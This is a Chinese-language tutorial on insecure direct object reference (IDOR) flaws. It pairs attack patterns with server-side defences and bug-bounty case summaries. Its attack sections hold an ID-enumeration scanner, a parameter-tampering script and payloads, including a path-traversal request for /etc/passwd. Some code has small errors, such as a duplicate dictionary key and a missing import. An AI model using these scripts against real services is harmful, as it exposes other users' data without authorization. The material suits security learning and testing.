# IDOR 不安全直接物件參照完整指南

> **OWASP A01:2021 - Broken Access Control**  
> **最後更新**: 2026-07-26  
> **風險等級**: 🔴 CRITICAL  
> **CVE**: CWE-639

---

## 核心概念

**IDOR（Insecure Direct Object Reference，不安全直接物件參照）** 是指應用程式使用使用者可控制的輸入來直接存取物件（如資料庫記錄、文件、帳號），但沒有驗證使用者是否有權限存取該物件。

### 核心問題

```
正常請求：
GET /api/orders/1001   ← 使用者 A 的訂單
回應：{"order_id": 1001, "user": "A", "total": 500}

IDOR 攻擊：
GET /api/orders/1002   ← 使用者 B 的訂單（A 沒有權限！）
回應：{"order_id": 1002, "user": "B", "total": 9999}  ← 成功存取！
```

---

## IDOR 類型分類

### 1. 數字 ID 枚舉

```bash
# 原始請求
GET /api/user/profile?id=1001

# 攻擊：遞增 ID
GET /api/user/profile?id=1002
GET /api/user/profile?id=1003
GET /api/user/profile?id=1004
```

### 2. 文件路徑 IDOR

```bash
# 原始請求
GET /download?file=invoice_user123.pdf

# 攻擊：猜測其他用戶的文件
GET /download?file=invoice_user124.pdf
GET /download?file=invoice_admin.pdf
GET /download?file=../../../etc/passwd
```

### 3. GUID/UUID IDOR

```bash
# 即使是 UUID 也可能存在 IDOR
GET /api/documents/550e8400-e29b-41d4-a716-446655440000

# 如果 UUID 可預測或可從其他地方獲取
GET /api/documents/550e8400-e29b-41d4-a716-446655440001
```

### 4. 間接 IDOR（參數篡改）

```bash
# 原始請求
POST /api/transfer
{"from_account": "ACC-001", "to_account": "ACC-999", "amount": 100}

# 攻擊：修改 from_account 為他人帳號
POST /api/transfer
{"from_account": "ACC-002", "to_account": "ACC-999", "amount": 100}
```

---

## 攻擊場景與 Payload

### 場景 1: 帳號資訊洩露

```bash
# 1. 登入後取得自己的 ID
GET /api/profile
回應: {"user_id": 1001, "name": "Alice"}

# 2. 枚舉其他用戶
for i in range(1000, 2000):
    GET /api/profile?user_id={i}

# 3. 取得管理員資訊
GET /api/profile?user_id=1  # 通常 ID=1 是管理員
```

### 場景 2: 訂單/交易記錄

```bash
# 原始訂單 URL
GET /orders/view/ORD-2024-001

# 枚舉其他訂單
GET /orders/view/ORD-2024-002
GET /orders/view/ORD-2024-003

# 自動化枚舉腳本
python3 idor_enum.py --url "https://target.com/orders/view/ORD-2024-" --range 1 1000
```

### 場景 3: 密碼重設 Token

```bash
# 密碼重設請求
POST /api/reset-password
{"email": "victim@example.com"}

# 回應包含 token（或 token 在 URL 中）
GET /reset?token=abc123&user_id=1002

# IDOR：修改 user_id 重設他人密碼
GET /reset?token=abc123&user_id=1001  # 重設管理員密碼
```

### 場景 4: API 端點 IDOR

```bash
# REST API 常見 IDOR 模式
GET    /api/v1/users/{id}          # 讀取用戶
PUT    /api/v1/users/{id}          # 修改用戶
DELETE /api/v1/users/{id}          # 刪除用戶
GET    /api/v1/users/{id}/orders   # 讀取訂單
GET    /api/v1/files/{id}/download # 下載文件
```

---

## 自動化查找工具

### 1. Burp Suite IDOR 枚舉

```
1. 攔截包含 ID 的請求
2. 右鍵 → Send to Intruder
3. 標記 ID 參數位置
4. Payloads → Numbers (1 to 10000)
5. 分析回應長度差異
```

### 2. 自動化枚舉腳本

```python
#!/usr/bin/env python3
"""IDOR 自動化枚舉工具"""
import requests
import json
from concurrent.futures import ThreadPoolExecutor

class IDORScanner:
    def __init__(self, base_url, cookies=None, headers=None):
        self.base_url = base_url
        self.session = requests.Session()
        if cookies:
            self.session.cookies.update(cookies)
        if headers:
            self.session.headers.update(headers)
        self.findings = []
    
    def check_id(self, object_id):
        """檢查單個 ID"""
        url = f"{self.base_url}{object_id}"
        try:
            response = self.session.get(url, timeout=5)
            
            # 判斷是否成功存取（根據實際情況調整）
            if response.status_code == 200 and len(response.text) > 100:
                self.findings.append({
                    "id": object_id,
                    "url": url,
                    "status": response.status_code,
                    "size": len(response.text),
                    "preview": response.text[:100]
                })
                print(f"[FOUND] ID={object_id} | Size={len(response.text)}")
        except:
            pass
    
    def scan_range(self, start, end, workers=20):
        """批量掃描 ID 範圍"""
        print(f"[*] Scanning IDs {start} to {end}...")
        
        with ThreadPoolExecutor(max_workers=workers) as executor:
            executor.map(self.check_id, range(start, end + 1))
        
        print(f"\n[+] Found {len(self.findings)} accessible objects")
        return self.findings
    
    def generate_report(self, output_file="idor_findings.json"):
        """生成報告"""
        with open(output_file, 'w') as f:
            json.dump(self.findings, f, indent=2)
        print(f"[+] Report saved to {output_file}")

# 使用範例
scanner = IDORScanner(
    base_url="https://target.com/api/orders/",
    cookies={"session": "your_session_cookie"},
    headers={"Authorization": "Bearer your_token"}
)

findings = scanner.scan_range(1000, 2000)
scanner.generate_report()
```

### 3. 參數篡改測試

```python
import requests

def test_parameter_tampering(url, original_params, test_values):
    """測試參數篡改"""
    session = requests.Session()
    
    # 先取得正常回應作為基準
    baseline = session.post(url, json=original_params)
    baseline_size = len(baseline.text)
    
    print(f"[*] Baseline response size: {baseline_size}")
    
    for param_name, test_value in test_values.items():
        modified_params = original_params.copy()
        modified_params[param_name] = test_value
        
        response = session.post(url, json=modified_params)
        
        if response.status_code == 200 and len(response.text) != baseline_size:
            print(f"[VULN] Parameter tampering successful!")
            print(f"  Parameter: {param_name} = {test_value}")
            print(f"  Response size: {len(response.text)}")

# 使用範例
test_parameter_tampering(
    url="https://target.com/api/profile/update",
    original_params={"user_id": 1001, "name": "Alice"},
    test_values={"user_id": 1, "user_id": 1002}  # 嘗試修改為管理員或他人
)
```

---

## 防禦措施

### 1. 伺服器端授權驗證

```python
from functools import wraps
from flask import request, jsonify, g

def require_ownership(resource_type):
    """裝飾器：驗證資源所有權"""
    def decorator(f):
        @wraps(f)
        def decorated_function(*args, **kwargs):
            resource_id = kwargs.get('resource_id') or request.args.get('id')
            current_user_id = g.current_user.id
            
            # 查詢資源並驗證所有者
            resource = db.query(resource_type).filter_by(id=resource_id).first()
            
            if not resource:
                return jsonify({"error": "Not found"}), 404
            
            if resource.user_id != current_user_id and not g.current_user.is_admin:
                return jsonify({"error": "Forbidden"}), 403
            
            return f(*args, **kwargs)
        return decorated_function
    return decorator

# 使用
@app.route('/api/orders/<int:resource_id>')
@require_ownership(Order)
def get_order(resource_id):
    order = Order.query.get(resource_id)
    return jsonify(order.to_dict())
```

### 2. 使用間接參照（Indirect Reference Map）

```python
import secrets
import redis

r = redis.Redis()

class IndirectReferenceMap:
    """將真實 ID 映射為隨機 Token，防止 IDOR"""
    
    def create_reference(self, user_id, real_id, ttl=3600):
        """為特定用戶創建間接參照"""
        token = secrets.token_urlsafe(32)
        key = f"ref:{user_id}:{token}"
        r.setex(key, ttl, str(real_id))
        return token
    
    def resolve_reference(self, user_id, token):
        """解析間接參照，驗證所有權"""
        key = f"ref:{user_id}:{token}"
        real_id = r.get(key)
        
        if not real_id:
            raise PermissionError("Invalid or expired reference")
        
        return int(real_id)

# 使用範例
ref_map = IndirectReferenceMap()

# 生成 API 回應時，使用 token 替代真實 ID
@app.route('/api/orders')
def list_orders():
    user_id = g.current_user.id
    orders = Order.query.filter_by(user_id=user_id).all()
    
    result = []
    for order in orders:
        token = ref_map.create_reference(user_id, order.id)
        result.append({
            "token": token,  # 使用 token 而非真實 ID
            "total": order.total,
            "status": order.status
        })
    
    return jsonify(result)

# 存取時解析 token
@app.route('/api/orders/<token>')
def get_order(token):
    user_id = g.current_user.id
    
    try:
        real_id = ref_map.resolve_reference(user_id, token)
    except PermissionError:
        return jsonify({"error": "Forbidden"}), 403
    
    order = Order.query.get(real_id)
    return jsonify(order.to_dict())
```

### 3. 使用 UUID 替代自增 ID

```python
import uuid
from sqlalchemy import Column, String
from sqlalchemy.ext.declarative import declarative_base

Base = declarative_base()

class Order(Base):
    __tablename__ = 'orders'
    
    # ❌ 使用自增 ID（容易枚舉）
    # id = Column(Integer, primary_key=True, autoincrement=True)
    
    # ✅ 使用 UUID（難以枚舉）
    id = Column(String(36), primary_key=True, default=lambda: str(uuid.uuid4()))
    user_id = Column(String(36), nullable=False)
    total = Column(Float)
```

### 4. 速率限制防止枚舉

```python
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

limiter = Limiter(
    app,
    key_func=get_remote_address,
    default_limits=["200 per day", "50 per hour"]
)

@app.route('/api/orders/<order_id>')
@limiter.limit("10 per minute")  # 限制枚舉速度
def get_order(order_id):
    # ...
```

---

## 真實案例

### 案例 1: Facebook IDOR (2015)

**漏洞**：可以刪除任何人的照片
**Payload**：修改 `photo_id` 參數
**賞金**：$12,500

### 案例 2: Uber IDOR (2016)

**漏洞**：可以查看任意司機的個人資訊
**Payload**：`GET /api/v1/drivers/{driver_id}`
**影響**：洩露司機姓名、電話、車牌

### 案例 3: Instagram IDOR (2019)

**漏洞**：可以查看私人帳號的貼文
**Payload**：修改 GraphQL 查詢中的 `user_id`
**賞金**：$30,000

---

## 📚 參考資源

- [OWASP IDOR](https://owasp.org/www-chapter-ghana/assets/slides/IDOR.pdf)
- [PortSwigger Access Control](https://portswigger.net/web-security/access-control/idor)
- [HackerOne IDOR Reports](https://hackerone.com/hacktivity?querystring=IDOR)
